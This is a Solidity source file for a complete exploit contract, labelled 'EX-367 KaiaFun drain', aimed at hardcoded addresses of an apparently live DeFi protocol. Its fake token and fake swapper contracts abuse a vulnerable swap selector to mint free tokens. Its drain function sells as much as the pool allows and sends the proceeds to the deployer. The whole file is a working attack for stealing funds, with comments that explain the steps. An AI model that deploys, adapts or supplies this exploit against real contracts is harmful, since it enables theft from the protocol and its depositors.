// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWKLAY is IERC20Like {
    function withdraw(uint256) external;
}
interface IDiamond {
    function estimateSell(address token, uint256 amount) external view returns (uint256);
}

/// @notice Fake token that returns fixed balance/true for approve/transferFrom as expected by the
/// vulnerable KaiaFun swap helper selector 0x1e00f168.
contract BadToken {
    function balanceOf(address) external pure returns (uint256) { return 1 ether; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
}

/// @notice Fake swapper: selector 0xd44107a4 call returns an arbitrary uint256 (2e18) as WKLAY out.
contract BadSwapper {
    fallback() external payable {
        uint256 v = 2 ether;
        assembly { mstore(0, v) return(0, 32) }
    }
}

/// @notice EX-367 KaiaFun drain. Constructor mints free curve tokens via selector 0x1e00f168 in
/// block N. KaiaFun enforces "one block, one function", so drain() must be sent in a later block N+1.
/// Then it sells the curve tokens for WKLAY, unwraps WKLAY->KAIA, and sends KAIA to msg.sender.
contract KaiaDrain {
    address public constant DIAMOND = 0x080F8b793FE69Fe9e65b5aE17b10F987c95530Bf;
    address public constant WKLAY   = 0x19Aac5f612f524B754CA7e7c41cbFa2E981A4432;
    address public constant TARGET  = 0x01827bdcF8010D25D69EF89A73242Ebd52E94D60;

    uint256 public immutable mintBlock;
    uint256 public minted;
    address public owner;

    constructor() {
        owner = msg.sender;
        mintBlock = block.number;
        BadToken bt = new BadToken();
        BadSwapper sw = new BadSwapper();
        address[] memory tokens = new address[](2);
        tokens[0] = address(bt);
        tokens[1] = WKLAY;
        address[] memory pools = new address[](1);
        pools[0] = address(0xdead);
        (bool ok, bytes memory ret) = DIAMOND.call(
            abi.encodeWithSelector(
                bytes4(0x1e00f168),
                address(bt),
                uint256(1),
                address(sw),
                tokens,
                pools,
                TARGET,
                uint256(0)
            )
        );
        require(ok, "fake buy failed");
        minted = IERC20Like(TARGET).balanceOf(address(this));
        require(minted > 0, "no mint");
    }

    /// @notice Must be called in a strictly later block than deployment/mint (KaiaFun per-block guard).
    function drain() external {
        require(msg.sender == owner, "owner");
        require(block.number > mintBlock, "next block required");
        uint256 diamondBefore = IERC20Like(WKLAY).balanceOf(DIAMOND);
        uint256 lo = 0;
        uint256 hi = minted;
        while (lo < hi) {
            uint256 mid = (lo + hi + 1) / 2;
            uint256 out = IDiamond(DIAMOND).estimateSell(TARGET, mid);
            if (out <= diamondBefore) lo = mid; else hi = mid - 1;
        }
        uint256 sellAmt = lo;
        require(sellAmt > 0, "no sell");
        (bool ok,) = DIAMOND.call(
            abi.encodeWithSelector(bytes4(0x0abd31a2), TARGET, sellAmt, uint256(0), false)
        );
        require(ok, "sell failed");
        uint256 wk = IERC20Like(WKLAY).balanceOf(address(this));
        IWKLAY(WKLAY).withdraw(wk);
        (bool sent,) = owner.call{value: address(this).balance}("");
        require(sent, "send");
    }

    receive() external payable {}
}
